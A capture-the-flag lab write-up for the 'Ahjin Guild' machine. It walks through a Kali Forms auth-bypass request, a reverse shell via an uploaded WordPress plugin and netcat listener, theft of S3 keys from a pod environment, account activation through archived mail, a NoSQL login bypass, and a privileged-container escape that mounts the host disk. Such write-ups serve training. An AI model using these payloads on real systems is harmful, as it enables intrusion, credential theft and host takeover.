# Ahjin Guild

## Overview

**Ahjin Guild** is a medium-difficulty machine. The player steps into an infrastructure where a single-node k3s cluster hosts a public WordPress site, a Gitea instance, an internal mail server, and a monitoring dashboard.

The goal is to get the flag at `/root/flag.txt` on the cluster node.

The intended path, in short :

1. **Kali Forms 2.4.9 (CVE-2026-3584)** — an unauthenticated CVE grants WordPress admin privileges; from there you land in the pod, since a WordPress admin can execute code in several ways.
2. **Over-privileged S3 key** — S3 credentials in the WordPress pod environment also grant read access to the `mail-archive` bucket.
3. **Leaking emails** — register a Gitea account with a corporate address and recover the activation link from the archives in the bucket.
4. **NoSQL injection** — the `ahjin/kubewatch` repository reveals a hidden debug route, reachable after bypassing the login with a NoSQL injection.
5. **Privileged debug console** — the hidden route runs commands as root inside the KubeWatch pod.
6. **Container escape** — the pod is privileged, so mount the node's root disk and read the flag.

![Ahjin Guild recruitment site](./public/writeups/ahjin-guild/images/01-wordpress-site.png)

## 1. Recon

A full port scan shows only SSH and HTTP/HTTPS exposed:

```bash
nmap -sT -Pn -p- 10.10.20.20
# 22/tcp  open  ssh
# 80/tcp  open  http
# 443/tcp open  https
```

![Nmap port scan](./public/writeups/ahjin-guild/images/10-terminal-nmap.png)

The default page on port 80 is a bare placeholder — the real applications are served as **name-based virtual hosts** behind Traefik. Fuzzing the `Host` header against a wordlist turns up three corporate hostnames:

```bash
ffuf -u http://10.10.20.20/ -H "Host: FUZZ.ahjin.corp" \
  -w subdomains.txt -fs <size-of-default-page>
# www.ahjin.corp      -> WordPress site
# git.ahjin.corp      -> Gitea
# monitor.ahjin.corp  -> KubeWatch dashboard
```

Add them to `/etc/hosts` so the names resolve to the target:

```bash
echo "10.10.20.20 www.ahjin.corp git.ahjin.corp monitor.ahjin.corp" | sudo tee -a /etc/hosts
```

Browsing `http://www.ahjin.corp/` shows a small corporate WordPress site whose **Contact** page embeds a Kali Forms form:

![Contact page with Kali Forms](./public/writeups/ahjin-guild/images/02-wordpress-contact.png)

WordPress gives its plugins away in the page source: every enqueued script and style carries the plugin path and a `?ver=` cache-busting string. A single `grep` over the homepage HTML is enough to spot the installed plugins — and their exact versions — before touching anything else:

```bash
curl -s http://www.ahjin.corp/ | grep -oE "wp-content/plugins/[^?\"']+\?ver=[0-9.]+" | sort -u
# wp-content/plugins/kali-forms/public/assets/submissions/frontend/js/kaliforms-submissions.js?ver=2.4.9
```

Kali Forms **2.4.9** is right there in the markup — a known-vulnerable version.

## 2. Foothold: Kali Forms 2.4.9 (CVE-2026-3584)

We already spotted **2.4.9** in the page source; the plugin's public readme confirms it:

```bash
curl -s http://www.ahjin.corp/wp-content/plugins/kali-forms/README.txt | grep -i "stable tag"
# Stable tag: 2.4.9
```

Version 2.4.9 is affected by **CVE-2026-3584**, an unauthenticated RCE / authentication-bypass in the `kaliforms_form_process` AJAX handler (see the [Wordfence advisory](https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/kali-forms/kali-forms-249-unauthenticated-remote-code-execution-via-form-process) and a public [PoC on GitHub](https://github.com/Yucaerin/CVE-2026-3584)). The handler accepts POSTed `data[...]` fields and turns them into placeholders. One of the placeholders, `{entryCounter}`, is later invoked with:

```php
call_user_func($placeholdered_data['{entryCounter}'], $this->post->ID);
```

By setting `data[entryCounter]=wp_set_auth_cookie` and choosing `data[formId]=1` (an existing post owned by the administrator), the handler calls `wp_set_auth_cookie(1)`. The response sets a valid WordPress login cookie for user ID 1.

Browse to the contact page through Burp so the `POST /wp-admin/admin-ajax.php` request lands in the proxy history, then send it to **Repeater**. The request needs the form's `ajax_nonce`; it is embedded in the contact page's HTML (the PoC script above pulls it automatically), so it travels with the captured request. Set the body to `action=kaliforms_form_process`, `data[formId]=1`, `data[entryCounter]=wp_set_auth_cookie`, and the `data[nonce]` already present in the captured request, then send it. The response sets a `wordpress_logged_in` cookie for user ID 1:

![Kali Forms callable injection in Burp Repeater — the response sets wordpress_logged_in](./public/writeups/ahjin-guild/images/burp-ajin-01-kaliforms.png)

The plugin uploader is an intended WordPress admin feature, so the administrator cookie is enough to turn admin access into code execution. Instead of hand-writing a one-line PHP shell, we can drop in a ready-made tool: [**RSWP — Reverse Shell WordPress Plugin**](https://github.com/4m3rr0r/Reverse-Shell-WordPress-Plugin), which ships a web terminal and a reverse-shell launcher behind a small admin UI.

Through **Plugins → Add Plugin → Upload Plugin**, upload the RSWP zip and activate it. A new **RSWP** item appears in the admin menu:

![RSWP dashboard installed in WordPress admin](./public/writeups/ahjin-guild/images/rswp-01-dashboard.png)

Start a listener on your VPN address (the WordPress pod is allowed to reach the player VPN range):

```bash
nc -lvnp 4444
```

Open **RSWP → Reverse Shell**, enter your VPN IP and listener port, and submit:

![RSWP reverse shell launcher](./public/writeups/ahjin-guild/images/rswp-02-reverse-form.png)

The pod connects back and you land as `www-data` inside the WordPress pod:

![Reverse shell caught from the WordPress pod as www-data](./public/writeups/ahjin-guild/images/rswp-03-reverse-shell.png)

## 3. S3 Keys and the Mail Archive

We already have a reverse shell as `www-data`. The WordPress pod turns out to carry backup credentials for Garage, the S3-compatible storage running in the cluster, right in its environment:

```bash
env | grep ^AHJIN_BACKUP_S3_
```

```text
AHJIN_BACKUP_S3_KEY=GK3568a8f42c068d9a2c454271
AHJIN_BACKUP_S3_REGION=garage
AHJIN_BACKUP_S3_BUCKET=ahjin-backups
AHJIN_BACKUP_S3_SECRET=97bae7...        # truncated
AHJIN_BACKUP_S3_ENDPOINT=http://storage.corp.svc.cluster.local:3900
```

The MinIO client `mc` is preinstalled in the WordPress image, so we can talk to Garage straight from the shell:

```bash
mc alias set bk $AHJIN_BACKUP_S3_ENDPOINT $AHJIN_BACKUP_S3_KEY $AHJIN_BACKUP_S3_SECRET
mc ls bk
```

```text
[2026-12-17 15:06:36 UTC]     0B ahjin-backups/
[2026-12-17 15:06:37 UTC]     0B mail-archive/
```

![S3 credentials and the two buckets, read from the reverse shell](./public/writeups/ahjin-guild/images/15-revshell-s3.png)

The backup key can see two buckets: its own `ahjin-backups` and **`mail-archive`**. That second permission is the over-privileged part — the key was only ever meant for WordPress backups.

The archive holds both old and live mail. Reading the oldest message explains the whole setup:

```bash
mc ls -r bk/mail-archive
mc cat bk/mail-archive/old/2026-11-02-welcome.eml
```

```text
From: Ahjin IT Desk <it-desk@ahjin.corp>
To: Sung Jinwoo <hunter_sung@ahjin.corp>
Subject: Your Ahjin Guild mailbox is ready

Hello Master,

Your guild mailbox hunter_sung@ahjin.corp is ready.
For now it is the only mailbox on our server (we are a small guild!).
Everything that goes through the mail server is also archived for compliance.
```

So `hunter_sung@ahjin.corp` is the only real mailbox, and **every message is archived**. In a real deployment a job like this might only run once a day; here it is compressed to **about once a minute** to keep the challenge playable, so the `live/` folder receives a copy of each new message within a minute.

## 4. Gitea Account via the Archived Confirmation Mail

`git.ahjin.corp` is a Gitea instance restricted to corporate addresses: sign-ups require an `@ahjin.corp` email, and anything else is rejected outright.

![Gitea rejects non-corporate email addresses](./public/writeups/ahjin-guild/images/16-gitea-register-restriction.png)

The account also stays inactive until its emailed confirmation link is opened — but because every mail is archived, we can register with `hunter_sung@ahjin.corp` and read our own confirmation message out of the `mail-archive` bucket:

1. Register a new Gitea user with email `hunter_sung@ahjin.corp`.
2. Wait up to a minute for the archiver to mirror the message into `mail-archive/live/<date>/`.
3. Read the new `.eml` and open the activation link inside it.

List the live folder and just dump the whole message — no clever filtering needed, read the `.eml` as-is:

```bash
mc ls -r bk/mail-archive/live
mc cat bk/mail-archive/live/2026-12-24/193700-1798140966.V801I20c0dM412593.eml
```

```text
From: "Ahjin Git" <git@ahjin.corp>
To: "hunter_sung" <hunter_sung@ahjin.corp>
Subject: Please activate your account
Content-Type: multipart/alternative; boundary=599ef6...
Content-Transfer-Encoding: quoted-printable

Hi *hunter_sung*, thanks for registering at Gitea: Git with a cup of tea!

Please click the following link to activate your account within *3 hours* :

http://git.ahjin.corp/user/activate?code=3D202612241936000180495f6d590bc5fa=
5c05c97f7a46ce63659c307d8568756e7465725f73756e67

Not working? Try copying and pasting it to your browser.
```

The body is **quoted-printable** encoded, which is why the URL looks mangled. Two rules decode it:

- `=3D` is an escaped `=`, so `code=3D...` is really `code=...`.
- a `=` at the **end of a line** is a soft line break — delete it and join the next line.

Apply both and you get the real, ready-to-use activation URL:

```text
http://git.ahjin.corp/user/activate?code=202612241936000180495f6d590bc5fa5c05c97f7a46ce63659c307d8568756e7465725f73756e67
```

(Any mail client that renders the message decodes this for you automatically — the HTML part of the same `.eml` already contains the clean `<a href>`.) Open the link, set a password, and the account is active.

Once logged in, the internal repository `ahjin/kubewatch` is visible. It is a small Flask application with a Stats dashboard and a source-level secret: a `POST /api/login` handler that passes user input straight into MongoDB and a hidden admin route.

![KubeWatch repository](./public/writeups/ahjin-guild/images/04-gitea-source-top.png)

![KubeWatch login source — raw MongoDB query](./public/writeups/ahjin-guild/images/05-gitea-source-nosqli.png)

```python
@app.post("/api/login")
def api_login():
    data = request.get_json(silent=True) or {}
    user = db.users.find_one({"username": data.get("username"),
                             "password": data.get("password")})
```

Both fields are dropped straight into the query with no validation — a NoSQL-injection sink we come back to and exploit in the next section. Further down in `app.py` is a route that is not linked anywhere in the UI:

![KubeWatch hidden debug route](./public/writeups/ahjin-guild/images/06-gitea-source-debug-route.png)

```python
@app.route("/cr4zy-d3bug1ng", methods=["GET", "POST"])
def debug():
    if not logged_in():
        return redirect(url_for("login"))
    if session.get("role") != "admin":
        return render_template("locked.html"), 403
```

The route requires an admin session and runs shell commands inside the KubeWatch pod. The deployment manifest shows that the pod runs with `privileged: true`.

## 5. NoSQL Injection and the Hidden Debug Console

The public login form is at `monitor.ahjin.corp`:

![KubeWatch login page](./public/writeups/ahjin-guild/images/07-kubewatch-login.png)

The page posts JSON to `/api/login`, and the source we just read drops `password` straight into the Mongo query. A normal browser login only ever sends strings, so we replay the login once with a JSON body where the password is a Mongo operator instead of a string:

```json
POST /api/login    (Content-Type: application/json)
{"username": "admin", "password": {"$ne": ""}}
```

`{"$ne": ""}` means "not equal to empty string", so the query matches the admin document without knowing the password. The server replies `200 OK` with `"role":"admin"` and sets an admin `session` cookie:

![NoSQL injection in Burp Repeater — the {"$ne":""} password returns 200 OK with role:admin and an admin session cookie](./public/writeups/ahjin-guild/images/burp-ajin-02-nosqli.png)

Loading the dashboard with that cookie shows the **Stats** page — nodes and pods, but no flag:

![KubeWatch stats page](./public/writeups/ahjin-guild/images/08-kubewatch-stats.png)

With the admin session, browse to the hidden route we found in the Gitea source, `http://monitor.ahjin.corp/cr4zy-d3bug1ng`. It is a **Node diagnostics** page with a command box that runs shell commands inside the KubeWatch pod — and because the pod is `privileged: true`, those commands run as root.

## 6. Container Escape to the Node

Because the console runs as root in a `privileged` pod, the node's own disks are exposed inside the container under `/dev`. A single command in the diagnostics box performs the whole escape:

```bash
id                                       # uid=0(root) — root in the pod
lsblk -lnpo NAME,SIZE,TYPE | grep part   # list the node's partitions
D=$(mktemp -d)                           # a throwaway mount point
mount /dev/sda1 "$D"                      # mount the node's root filesystem
cat "$D/root/flag.txt"                    # read the flag from the host
umount "$D"; rmdir "$D"                   # clean up
```

What each step does:

- `lsblk` shows the block devices the privileged pod can see; `/dev/sda1` (≈20 G) is the **node's** root partition, not the container's.
- `mount /dev/sda1 "$D"` mounts the host root filesystem inside the pod — a privileged container is allowed to do this, which is the whole point of the misconfiguration.
- `cat "$D/root/flag.txt"` then reads `/root/flag.txt` on the node itself.

Pasting it into the Node diagnostics box returns root, the partition list, and the flag:

![Node diagnostics console: root, the host disk, and the flag](./public/writeups/ahjin-guild/images/09-kubewatch-debug.png)

```text
shellmates{kumb3rn4t13s_w4s_n3v3r_fun_t0_pl4y_w1th_fr0m_th3_st4rt}
```

<img src="./public/writeups/ahjin-guild/images/sung-jinwoo.gif" alt="Sung Jinwoo" style="width:100%;height:auto;display:block;">
